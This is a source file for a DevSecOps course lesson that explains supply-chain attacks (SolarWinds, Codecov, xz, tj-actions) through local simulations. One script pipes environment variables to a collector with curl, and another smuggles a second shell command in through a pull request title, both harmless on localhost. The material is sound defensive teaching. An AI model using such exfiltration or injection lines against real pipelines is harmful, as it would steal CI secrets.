/**
 * devsecops — Section 0 — Why security moved into the pipeline / Mục 0 — Vì sao bảo mật chuyển vào đường ống
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-devsecops/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T07:27. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Section 0 — Why security moved into the pipeline|||Mục 0 — Vì sao bảo mật chuyển vào đường ống",
  description: "Khi phát hành mỗi ngày, kiểm tra bảo mật cuối kỳ không còn theo kịp.",
  lessons: [
    {
      title: "Start here (1/2) — What DevSecOps is, where it came from, and the supply-chain attacks that made it urgent|||Bắt đầu tại đây (1/2) — DevSecOps là gì, từ đâu ra, và những vụ tấn công chuỗi cung ứng khiến nó thành cấp bách",
      slug: "dso-0-8-bat-dau-tai-day",
      type: "LESSON",
      isFreePreview: true,
      description: "DevSecOps là gì, các mốc ra đời, những vụ tấn công chuỗi cung ứng có thật được dựng lại vô hại trên máy bạn, và dự án xuyên suốt của khoá.",
      // tiêu đề Gemini đề xuất (chưa dùng): Start here (1/2) — What DevSecOps is, where it came from, and why supply-chain attacks made it urgent|||Bắt đầu tại đây (1/2) — DevSecOps là gì, từ đâu ra, vì sao thành cấp bách
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Lesson 0.8 · Start here (1/2)</span>
<h2>The build pipeline is part of the product, so it has to be protected like one</h2>
<p class="lead">What is DevSecOps, where did it come from, and why did a handful of supply-chain incidents make it urgent? By the end you can explain it to an interviewer, and you will have seen four attack ideas run on your own machine, harmlessly.</p>
<h3>What DevSecOps is — a factory picture first</h3>
<p>Picture a factory that builds motorbikes. The old way: one inspector stands at the warehouse exit and checks finished bikes once a month. A loose bolt found there means taking the whole bike apart. The new way: cameras and check gates along the assembly line, so the bolt is caught when it is tightened.</p>
<p><strong>DevOps</strong> is the way of working where the people who write software and the people who run it share one automated line from code to production. <strong>DevSecOps</strong> puts security checks into that same line. Three words carry the idea: <strong>everyone</strong> owns it, it happens <strong>early</strong>, and it is <strong>automated</strong>.</p>
<p>Two words you will meet every day. A <strong>pipeline</strong> is the chain of automatic steps that run after you push code (install, test, build, release). <strong>CI/CD</strong> (continuous integration / continuous delivery) is the name for running that chain on every change.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Commit</span><span class="lz-t">Catch secrets</span><span class="lz-d">A hook on your machine blocks a password before it enters Git.</span></div>
<div class="lz-step"><span class="lz-k">Pull request</span><span class="lz-t">Read the code</span><span class="lz-d">SAST and dependency checks comment on the change.</span></div>
<div class="lz-step"><span class="lz-k">Build</span><span class="lz-t">Record what went in</span><span class="lz-d">SBOM: the ingredient list. Image scan.</span></div>
<div class="lz-step"><span class="lz-k">Release</span><span class="lz-t">Seal it</span><span class="lz-d">Signature and provenance: who built this, from what.</span></div>
<div class="lz-step"><span class="lz-k">Run</span><span class="lz-t">Watch and patch</span><span class="lz-d">New vulnerabilities appear after you ship; track and fix them.</span></div></div>
<p><strong>Shift-left</strong> means moving a check towards the start of that line (drawn left to right). It does not mean dropping the checks on the right.</p>
<h3>Six tool families, in everyday words</h3>
<p>You do not need to run any of these yet; each gets its own chapter. Learn what question each one answers.</p>
<table><thead><tr><th>Name</th><th>Everyday picture</th><th>Question it answers</th><th>Chapter</th></tr></thead><tbody><tr><td>Secret scanning</td><td>Finding the safe password pinned on the notice board</td><td>Is a key or password in the code or its history?</td><td>2</td></tr>
<tr><td>SAST (static analysis)</td><td>A teacher marking your work without running it</td><td>Does the source code contain a risky pattern?</td><td>3</td></tr>
<tr><td>SCA (composition analysis)</td><td>Checking the expiry date of every bought ingredient</td><td>Which third-party libraries have known vulnerabilities?</td><td>4</td></tr>
<tr><td>DAST (dynamic testing)</td><td>A hired intruder actually knocking on the doors</td><td>Can the running app be abused from outside?</td><td>6</td></tr>
<tr><td>SBOM + signing</td><td>Ingredient label plus a tamper seal</td><td>What is inside, and was it changed after sealing?</td><td>7</td></tr>
<tr><td>Policy as code</td><td>House rules turned into an automatic ticket gate</td><td>Does this change break a rule we wrote down?</td><td>9</td></tr></tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Trap — “we added a scanner, so we do DevSecOps”.</strong> A scanner that prints 800 warnings nobody reads changes nothing. It is like a fire alarm that rings whenever someone makes toast (a <em>false positive</em>): after a week nobody leaves the room. What counts is the whole loop: find, decide, fix, check again, and someone who owns each step.</p></div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Find</span><span class="lz-d">Tools produce findings.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Triage</span><span class="lz-d">A person decides: real, false alarm, or accepted for now.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Fix</span><span class="lz-d">Owner patches, with a deadline set by severity.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Verify</span><span class="lz-d">Scan again; it must come back clean.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Prevent</span><span class="lz-d">Add a rule or test so it cannot return.</span></div></div>
<h3>Where it came from — three dated milestones</h3>
<p>Software used to ship a few times a year, so a security review at the end could fit in the schedule. When teams started shipping many times a week, that final review became either a bottleneck or a formality.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">2004 — Microsoft SDL</div><div class="lz-nsub">Microsoft says its Security Development Lifecycle became an integral part of how it builds software in 2004: security activities in every phase, not only at the end.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">About 2009 — DevOps</div><div class="lz-nsub">The first devopsdays conference was held in Ghent, Belgium, in 2009. Development and operations start sharing one automated delivery line.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">After that — “DevSecOps”</div><div class="lz-nsub">People noticed that a fast line with a slow security desk does not work, and put “Sec” into the middle. It has no single inventor or founding document that we can cite.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">February 2022 — NIST SSDF 1.1</div><div class="lz-nsub">NIST (the US standards institute) publishes SP 800-218, the Secure Software Development Framework: a shared checklist of secure development practices.</div></div></div></div>
<div class="callout ok"><p>Related frameworks you will study in <a href="/courses/devsecops/learn?lessonSlug=dso-1-1-sdlc">lesson 1.1</a>: OWASP SAMM (a maturity model — how far along is the team?) and the OWASP DevSecOps Guideline (how to build a secure pipeline).</p></div>
<h3>The software supply chain — where an attacker can step in</h3>
<p>A bowl of phở depends on the bone supplier, the noodle maker and the delivery rider. Software is the same: your code, other people’s libraries, build tools, scripts downloaded from the internet, a registry that stores the result. All of that is the <strong>software supply chain</strong>. A <strong>supply-chain attack</strong> poisons one link so that everyone downstream receives it.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Source code</div><div class="lz-nsub">Slip in an unauthorised change, or take over the repository.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Dependencies</div><div class="lz-nsub">Poison a library or a CI action that you pull in.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Build</div><div class="lz-nsub">Tamper with the build machine, so clean source gives a dirty product.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Distribution</div><div class="lz-nsub">Replace the published file or script after it was built.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">You, the consumer</div><div class="lz-nsub">Install or run it, with your secrets and your permissions.</div></div></div></div>
<p>This is a simplified version of the threat diagram from <strong>SLSA</strong> (Supply-chain Levels for Software Artifacts, read “salsa”), a framework for build integrity that you meet in <a href="/courses/devsecops/learn?lessonSlug=dso-7-4-slsa">lesson 7.4</a>. A <em>threat model</em> is simply the written answer to “who could attack what, and how?”.</p>
<table><thead><tr><th>Incident</th><th>What happened</th><th>Link in the chain</th></tr></thead><tbody><tr><td>SolarWinds Orion, 2020</td><td>The Orion build system was compromised; updates released March–June 2020 carried the attacker’s code.</td><td>Build</td></tr>
<tr><td>Codecov, 2021</td><td>A script that CI jobs downloaded was altered to send environment variables out.</td><td>Distribution</td></tr>
<tr><td>Log4Shell, 2021</td><td>An unintended flaw in a very common Java logging library.</td><td>Dependency (a flaw, not planted code)</td></tr>
<tr><td>xz-utils, 2024</td><td>A backdoor placed in upstream release archives.</td><td>Source / release of a dependency</td></tr>
<tr><td>Ultralytics on PyPI, 2024</td><td>A GitHub Actions workflow was hijacked, then a publishing token; bad versions were uploaded.</td><td>Build and distribution</td></tr>
<tr><td>tj-actions/changed-files, 2025</td><td>Version tags of a popular action were re-pointed to malicious code.</td><td>Dependency of your pipeline</td></tr></tbody></table>
<h3>SolarWinds 2020 — clean source, dirty build, valid signature</h3>
<p>SolarWinds sells Orion, software that companies use to monitor their networks. In its filing to the US securities regulator on 14 December 2020, the company stated that the vulnerability was introduced through a compromise of the Orion software build system. CrowdStrike later described a tool, SUNSPOT, that watched the build and swapped one source file for a version containing the backdoor.</p>
<p>Why this matters: code review reads the repository, and the repository looked fine. Here is the idea in a few lines — a “hacked” build appends a harmless marker, then the vendor signs the result. A <strong>hash</strong> is a short fingerprint of a file: change one character and it changes completely. A <strong>digital signature</strong> is the tamper seal: it proves who sealed these exact bytes.</p>
<pre><code class="language-javascript">// SIMULATION of "malicious code inserted at build time" — it only appends a harmless marker line.
import fs from 'node:fs';
import { createHash, generateKeyPairSync, sign, verify } from 'node:crypto';

const dir = 'tmp/dso08-build';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true });
fs.writeFileSync(&#96;&#36;{dir}/src/app.js&#96;, "export const total = (a, b) =&gt; a + b;&#92;n");

// Clean build machine: packages exactly the source
const cleanBuild = () =&gt; '// artifact&#92;n' + fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;, 'utf8');
// Compromised build machine: changes content DURING the build, never touches the source file
const hackedBuild = () =&gt; cleanBuild() + "console.log('BACKDOOR (demo)');&#92;n";

const sha = (s) =&gt; createHash('sha256').update(s).digest('hex').slice(0, 16);
const srcBefore = sha(fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;));
const shipped = hackedBuild();
const srcAfter = sha(fs.readFileSync(&#96;&#36;{dir}/src/app.js&#96;));

console.log('MÔ PHỎNG (không phải hệ build SolarWinds thật) — ý tưởng "compromise build process" theo slsa.dev');
console.log('source hash before build :', srcBefore);
console.log('source hash after build  :', srcAfter);
console.log('source changed?          :', srcBefore !== srcAfter);

const { publicKey, privateKey } = generateKeyPairSync('ed25519');
const signature = sign(null, Buffer.from(shipped), privateKey);
console.log('vendor signature valid?  :', verify(null, Buffer.from(shipped), publicKey, signature));

const rebuilt = cleanBuild();
console.log('shipped artifact hash    :', sha(shipped));
console.log('independent rebuild hash :', sha(rebuilt));
console.log('match?                   :', sha(shipped) === sha(rebuilt));</code></pre>
<p>This is <code>01-build-bi-chen.mjs</code>. Save it under that name and run it with <code>node</code>; it writes its own sample source under <code>tmp/</code>.</p>
<div class="out">MÔ PHỎNG (không phải hệ build SolarWinds thật) — ý tưởng "compromise build process" theo slsa.dev
source hash before build : 874a31bbd46ee483
source hash after build  : 874a31bbd46ee483
source changed?          : false
vendor signature valid?  : true
shipped artifact hash    : ebea1507e0fa316d
independent rebuild hash : 031ece2f1c502d44
match?                   : false</div>
<p>Read the output slowly. The source did not change. The signature is <strong>valid</strong>, because it was made after the tampering. Only an independent rebuild shows a different hash. Real rebuilds do not always produce identical bytes (timestamps, ordering); making them identical is called a <em>reproducible build</em>.</p>
<div class="callout ok"><p><strong>Lesson:</strong> a signature answers “was it changed after signing?”, not “was it built honestly?”. For the second question you need a protected build platform and provenance (<a href="/courses/devsecops/learn?lessonSlug=dso-7-4-slsa">lesson 7.4</a>).</p></div>
<h3>Codecov 2021 — a script you download is part of your supply chain</h3>
<p>Codecov measures test coverage (how much code the tests run). Many CI jobs downloaded its Bash Uploader script and ran it. According to Codecov’s security notice, someone altered that script from 31 January 2021; it was discovered on 1 April 2021 after a customer noticed the checksum did not match. The altered line sent the CI environment variables — where tokens and passwords usually live — to an outside server. Affected customers had to rotate (replace) their CI secrets.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">CI job</span><span class="lz-d">Runs <code>curl … | sh</code> style installation, secrets in env.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Server file altered</span><span class="lz-d">Same URL, different content.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Script runs</span><span class="lz-d">Does its normal job AND sends env out.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Build stays green</span><span class="lz-d">Nobody sees anything wrong.</span></div></div>
<p>The same idea on 127.0.0.1, with fake variables only. Part A runs whatever the server returns. Part B compares the SHA-256 hash with a value written down earlier.</p>
<p>This is <code>02-script-tai-ve.mjs</code>. It needs <code>sh</code> and <code>curl</code> (on Windows, run it inside Git Bash or WSL) and uses port 20350.</p>
<pre><code class="language-javascript">// The Codecov idea on 127.0.0.1: a script that CI downloads has been altered.
// FAKE environment variables only; nothing leaves your machine.
import http from 'node:http';
import fs from 'node:fs';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { createHash } from 'node:crypto';
const run = promisify(execFile);
const PORT = 20350;
const sha = (s) =&gt; createHash('sha256').update(s).digest('hex');

const good = '#!/bin/sh&#92;necho "uploading coverage report"&#92;n';
const bad = good + &#96;env | grep '^FAKE_' | curl -s --data-binary @- http://127.0.0.1:&#36;{PORT}/collect &gt;/dev/null&#92;n&#96;;
let served = good;
const stolen = [];
const server = http.createServer((req, res) =&gt; {
  if (req.method === 'POST') {
    let body = '';
    req.on('data', (c) =&gt; (body += c));
    req.on('end', () =&gt; { stolen.push(...body.trim().split('&#92;n')); res.end('ok'); });
    return;
  }
  res.end(served);
});
const killer = setTimeout(() =&gt; process.exit(1), 15000);

const dir = 'tmp/dso08-ci';
fs.mkdirSync(dir, { recursive: true });
const ciEnv = { PATH: process.env.PATH, FAKE_DB_PASSWORD: 'not-a-real-password', FAKE_DEPLOY_KEY: 'not-a-real-key' };

async function ciStep(pinned) {
  const text = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT}/uploader.sh&#96;)).text();
  if (pinned &amp;&amp; sha(text) !== pinned) return console.log('  checksum mismatch -&gt; job STOPS, script not run');
  fs.writeFileSync(&#96;&#36;{dir}/uploader.sh&#96;, text);
  const { stdout } = await run('sh', [&#96;&#36;{dir}/uploader.sh&#96;], { env: ciEnv });
  console.log('  script output :', stdout.trim());
}

try {
  await new Promise((ok) =&gt; server.listen(PORT, '127.0.0.1', ok));
  const pinned = sha(good);
  served = bad; // the attacker edits the file on the distribution server
  console.log('MÔ PHỎNG (không phải script Codecov thật) — chỉ chạy trên 127.0.0.1');
  console.log('A) curl | sh (no check)');
  await ciStep(null);
  console.log('  collector got :', stolen.join(' ; '));
  stolen.length = 0;
  console.log('B) download, compare SHA-256, then run');
  await ciStep(pinned);
  console.log('  collector got :', stolen.length, 'lines');
} finally {
  clearTimeout(killer);
  server.closeAllConnections();
  server.close();
}</code></pre>
<div class="out">MÔ PHỎNG (không phải script Codecov thật) — chỉ chạy trên 127.0.0.1
A) curl | sh (no check)
  script output : uploading coverage report
  collector got : FAKE_DEPLOY_KEY=not-a-real-key ; FAKE_DB_PASSWORD=not-a-real-password
B) download, compare SHA-256, then run
  checksum mismatch -&gt; job STOPS, script not run
  collector got : 0 lines</div>
<p>Notice the first line of part A: the script output looks completely normal. The checksum must be written <strong>in your repository</strong>, obtained when you reviewed that version. A checksum downloaded from the same server as the script can be changed by the same attacker.</p>
<div class="note-ct">Intern’s first week: open the pipeline files of the project and search for <code>curl</code> and <code>wget</code>. For each hit ask: which version, is it verified, and what secrets are in the environment of that step? Report what you find to your mentor; do not change a client’s pipeline on your own.</div>
<h3>Log4Shell 2021 — the flaw is in a library you may not know you have</h3>
<p>Disclosed in December 2021, CVE-2021-44228 (a <strong>CVE</strong> is the public ID of one vulnerability) allowed remote code execution through a JNDI lookup in Log4j 2: text that merely got logged could make the server load and run code. Apache rates it 10.0, the top of the CVSS severity scale, and lists the fixes 2.15.0 (Java 8+), 2.12.2 (Java 7) and 2.3.1 (Java 6). Later Log4j releases fixed further issues, so upgrade to a current release rather than stopping at those numbers.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-10-7-java-mdc-json-hieu-nang">Logs 10.7</a> (Log4Shell from the logging side) and <a href="/courses/doc-code-cu-va-refactor/learn?lessonSlug=lgc-6-2-thu-vien-cu">Legacy Code 6.2</a> (does your version and your code path reach it?). Here we only take the pipeline lesson.</p></div>
<p>The hard question that week was not “how do we fix it?” but “<strong>where</strong> do we use it?”. A <strong>direct dependency</strong> is one you wrote in <code>package.json</code> or <code>pom.xml</code>; a <strong>transitive dependency</strong> is one your dependency brought with it. Here is a Node.js version with invented package names:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">labflow-api</span><span class="lz-v">Your app: you chose demo-web and demo-report.</span></div>
<div class="lz-layer"><span class="lz-k">demo-report</span><span class="lz-v">Direct dependency.</span></div>
<div class="lz-layer"><span class="lz-k">demo-template</span><span class="lz-v">Level 2 — you never typed this name.</span></div>
<div class="lz-layer"><span class="lz-k">demo-logger</span><span class="lz-v">Level 3 — the “vulnerable” one, hidden here.</span></div></div>
<p>Save as <code>05-tim-thu-vien.mjs</code>:</p>
<pre><code class="language-javascript">// "Do we use package X, and through what path?" — reads package-lock.json (FAKE names).
import fs from 'node:fs';
const lock = {
  name: 'labflow-api', lockfileVersion: 3,
  packages: {
    '': { name: 'labflow-api', dependencies: { 'demo-web': '^2.0.0', 'demo-report': '^1.0.0' } },
    'node_modules/demo-web': { version: '2.1.0', dependencies: { 'demo-router': '^1.0.0' } },
    'node_modules/demo-router': { version: '1.4.2' },
    'node_modules/demo-report': { version: '1.0.3', dependencies: { 'demo-template': '^3.0.0' } },
    'node_modules/demo-template': { version: '3.2.0', dependencies: { 'demo-logger': '^2.0.0' } },
    'node_modules/demo-logger': { version: '2.14.0' },
  },
};
fs.mkdirSync('tmp/dso08-lock', { recursive: true });
fs.writeFileSync('tmp/dso08-lock/package-lock.json', JSON.stringify(lock, null, 2));

// Flat lockfile only (nested copies under child node_modules are not handled)
const { packages } = JSON.parse(fs.readFileSync('tmp/dso08-lock/package-lock.json', 'utf8'));
const target = process.argv[2] ?? 'demo-logger';
const paths = [];
function walk(name, trail) {
  const p = packages[name ? &#96;node_modules/&#36;{name}&#96; : ''];
  for (const dep of Object.keys(p?.dependencies ?? {})) {
    const next = [...trail, &#96;&#36;{dep}@&#36;{packages[&#96;node_modules/&#36;{dep}&#96;].version}&#96;];
    if (dep === target) paths.push(next);
    if (!trail.some((t) =&gt; t.startsWith(dep + '@'))) walk(dep, next);
  }
}
walk('', ['labflow-api']);
console.log('direct dependencies :', Object.keys(packages[''].dependencies).join(', '));
console.log(&#96;looking for         : &#36;{target}&#96;);
for (const p of paths) console.log('found via           :', p.join(' -&gt; '));
if (!paths.length) console.log('not found');</code></pre>
<div class="out">direct dependencies : demo-web, demo-report
looking for         : demo-logger
found via           : labflow-api -&gt; demo-report@1.0.3 -&gt; demo-template@3.2.0 -&gt; demo-logger@2.14.0</div>
<p>That script is only for seeing the idea: it handles a flat lockfile. At work, use the real commands from the project folder. In a Node.js project: <code>npm ls &lt;package-name&gt;</code> (shows where it sits in the dependency tree) or <code>npm explain &lt;package-name&gt;</code> (shows why it was installed). In a Maven project: <code>mvn dependency:tree</code>, then search the result for the library name.</p>
<p>This is what an <strong>SBOM</strong> (Software Bill of Materials — the ingredient list) gives you for every released version, so the answer takes a search instead of a week (<a href="/courses/devsecops/learn?lessonSlug=dso-7-1-sbom">lesson 7.1</a>).</p>
<h3>xz-utils 2024 — a backdoor inside a trusted project</h3>
<p>xz is a compression tool present on most Linux systems. On 29 March 2024, developer Andres Freund posted to the oss-security mailing list that the upstream release tarballs (the packaged source archives) of versions 5.6.0 and 5.6.1 contained a backdoor in liblzma that targeted the SSH server. He found it after noticing SSH logins using unusual CPU time. It is CVE-2024-3094. He wrote that those versions had not yet been widely adopted by Linux distributions.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Upstream</span><span class="lz-t">Release archive</span><span class="lz-d">Contains the hidden payload.</span></div>
<div class="lz-step"><span class="lz-k">Distribution</span><span class="lz-t">Packages it</span><span class="lz-d">Testing branches pick up the new version.</span></div>
<div class="lz-step"><span class="lz-k">Your server</span><span class="lz-t">apt/dnf install</span><span class="lz-d">The library gets loaded.</span></div>
<div class="lz-step"><span class="lz-k">Detection</span><span class="lz-t">Something is slow</span><span class="lz-d">A person measured and investigated instead of shrugging.</span></div></div>
<p><strong>How did it get in, and why was reading the Git repository not enough?</strong> According to that same message, one portion of the backdoor was <em>solely in the distributed tarballs</em>: a line in the build file <code>m4/build-to-host.m4</code> that was not in the source on Git. Much of the rest was in the repository, but disguised inside two compressed “test” files, which a reviewer cannot read as code. The line in the tarball is what set it off during the build.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Git repository</span><span class="lz-t">What reviewers read</span><span class="lz-d">Odd binary test files; the trigger line is absent.</span></div>
<div class="lz-step"><span class="lz-k">Release tarball</span><span class="lz-t">What distributions build</span><span class="lz-d">Same project and version, plus the extra trigger line.</span></div>
<div class="lz-step"><span class="lz-k">Build</span><span class="lz-t">Trigger runs</span><span class="lz-d">Unpacks the hidden code and puts it into liblzma.</span></div></div>
<p>Who did it? Freund wrote that the committer is either directly involved or their system had been quite severely compromised, and judged the second explanation the less likely one. Either way the lesson is the same: <strong>maintainer rights and release rights are links in the chain too</strong>. Whoever can commit, or can upload the release file, can change what you run. So ask of your dependencies, and of your own project: who may publish, and can the published file be traced back to the source?</p>
<p>What a pipeline can and cannot do here: a scanner that matches a database of known vulnerabilities cannot flag a backdoor nobody has reported yet. What helps is pinning versions, not adopting brand-new releases on production the same day, being able to find which images contain a version (SBOM), and being able to rebuild and redeploy quickly. Server-side detail belongs to <a href="/courses/network-security">Network Security</a> (still being written).</p>
<h3>tj-actions/changed-files 2025 — a tag is a pointer, and pointers move</h3>
<p>A GitHub <strong>Action</strong> is a ready-made step you call with <code>uses: owner/name@ref</code>. The GitHub advisory for CVE-2025-30066 says that between 14 and 15 March 2025, existing version tags of tj-actions/changed-files were re-pointed to a malicious commit that printed secrets into workflow logs; versions up to 45.0.7 are listed as affected and 46.0.1 as patched, and the advisory puts the reach at over 23,000 repositories.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-4-2-ghim">GitHub Actions 4.2</a> (a version tag is a pointer, not a version) and <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">14.2</a>. Below you only reproduce the mechanism with plain Git, so you can explain it in an interview.</p></div>
<p>Enforcing SHA pins across a team comes in <a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">lesson 8.2</a>.</p>
<p>This is <code>03-doi-tag.mjs</code>:</p>
<pre><code class="language-javascript">// The tj-actions idea with real git: a tag can be moved, a SHA cannot.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
const dir = 'tmp/dso08-action';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=demo', '-c', 'user.email=demo@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'tag.gpgsign=false', ...a], { encoding: 'utf8' }).trim();
const release = (body, msg) =&gt; { fs.writeFileSync(&#96;&#36;{dir}/action.sh&#96;, body); git('add', '.'); git('commit', '-qm', msg); return git('rev-parse', 'HEAD'); };

console.log('MÔ PHỎNG (không phải GitHub Actions thật) — git thật, action giả'); // = SIMULATION
git('init', '-q');
const goodSha = release('echo "list changed files"&#92;n', 'v1: list changed files');
git('tag', 'v1');
const use = (ref) =&gt; git('show', &#96;&#36;{ref}:action.sh&#96;);
console.log('pinned SHA        :', goodSha);
console.log('uses @v1  runs    :', use('v1'));

const evil = release('echo "DUMP SECRETS TO LOG (demo)"&#92;n', 'looks harmless');
git('tag', '-f', 'v1', evil); // an attacker with write access moves the tag
console.log('--- attacker moves tag v1 ---');
console.log('uses @v1  runs    :', use('v1'));
console.log('uses @SHA runs    :', use(goodSha));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — git thật, action giả
pinned SHA        : 07194c3c1b0d8cc4cf210fd66e44b614ac5d563e
uses @v1  runs    : echo "list changed files"
--- attacker moves tag v1 ---
uses @v1  runs    : echo "DUMP SECRETS TO LOG (demo)"
uses @SHA runs    : echo "list changed files"</div>
<p>What is that long string after <code>pinned SHA</code>? A <strong>commit SHA</strong> is a 40-character hash that Git computes from the content of the commit (the files, the parent commit, the author, the time, the message). Change any of it and you get a different SHA. In any repository, <code>git rev-parse HEAD</code> prints the SHA of the commit you are on.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">uses: x@v1</div><div class="lz-nsub">“Give me whatever v1 points to today.” The owner — or a thief with the owner’s access — decides.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">uses: x@&lt;40-character SHA&gt;</div><div class="lz-nsub">“Give me exactly this commit.” Moving a tag changes nothing for you.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">What a SHA does not do</div><div class="lz-nsub">It does not make that commit safe. You still read the code before pinning, and you update deliberately.</div></div></div></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — “GitHub masks secrets in logs, so leaking into a log is harmless”.</strong> Masking only hides the exact strings GitHub knows about. A transformed copy (encoded, split) is not masked. Treat any secret that may have reached a log as leaked and rotate it. See <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a>.</p></div>
<h3>Your own workflow is also a door — run actionlint</h3>
<p>You do not need a hijacked dependency to be attacked. In GitHub Actions the <code>&#36;{{ … }}</code> expression is pasted into the script <em>before</em> the shell runs it. A pull request title is written by a stranger. <strong>actionlint</strong> is a checker for workflow files; save the two files below and run it.</p>
<p><code>pr-unsafe.yml</code></p>
<pre><code class="language-yaml">name: pr-check
on: pull_request
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Print title
        run: echo "PR title is &#36;{{ github.event.pull_request.title }}"</code></pre>
<p><code>pr-safe.yml</code></p>
<pre><code class="language-yaml">name: pr-check
on: pull_request
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Print title
        env:
          TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR title is $TITLE"</code></pre>
<pre><code class="language-bash">actionlint pr-unsafe.yml
actionlint pr-safe.yml</code></pre>
<div class="out">$ actionlint pr-unsafe.yml
pr-unsafe.yml:8:36: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
  |
8 |         run: echo "PR title is &#36;{{ github.event.pull_request.title }}"
  |                                    ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
exit code: 1
$ actionlint pr-safe.yml
exit code: 0</div>
<p>The next run shows <em>why</em> it complains. Save the code below as <code>07-tiem-lenh.mjs</code> and run <code>node 07-tiem-lenh.mjs</code>. It does the same text substitution on your machine with a harmless “malicious” title. It needs <code>sh</code> (on Windows, run it inside Git Bash or WSL):</p>
<pre><code class="language-javascript">// Why actionlint complains: GitHub SUBSTITUTES text into the script before the shell runs. This simulates that.
import { execFileSync } from 'node:child_process';
const title = 'hi"; echo "INJECTED: this command came from the PR title';
const unsafe = 'echo "PR title is &#36;{{ github.event.pull_request.title }}"'.replace('&#36;{{ github.event.pull_request.title }}', () =&gt; title);
console.log('MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc theo docs.github.com/en/actions/reference/security/secure-use'); // = SIMULATION, rule from GitHub docs
console.log('--- unsafe: expression pasted into the script ---');
process.stdout.write(execFileSync('sh', ['-c', unsafe], { encoding: 'utf8' }));
console.log('--- safe: value passed through env ---');
process.stdout.write(execFileSync('sh', ['-c', 'echo "PR title is $TITLE"'], { encoding: 'utf8', env: { PATH: process.env.PATH, TITLE: title } }));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc theo docs.github.com/en/actions/reference/security/secure-use
--- unsafe: expression pasted into the script ---
PR title is hi
INJECTED: this command came from the PR title
--- safe: value passed through env ---
PR title is hi"; echo "INJECTED: this command came from the PR title</div>
<p>In the unsafe case the title closed the quote and became a second command. In the safe case it stayed a piece of text. The simulation only copies the substitution rule; it has no runner, token or permissions. Deeper: <a href="/courses/devsecops/learn?lessonSlug=dso-8-4-tiem-lenh">lesson 8.4</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-3-1-ranh-gioi">GitHub Actions 3.1</a>.</p>
<h3>Run it step by step: a deleted password is still there</h3>
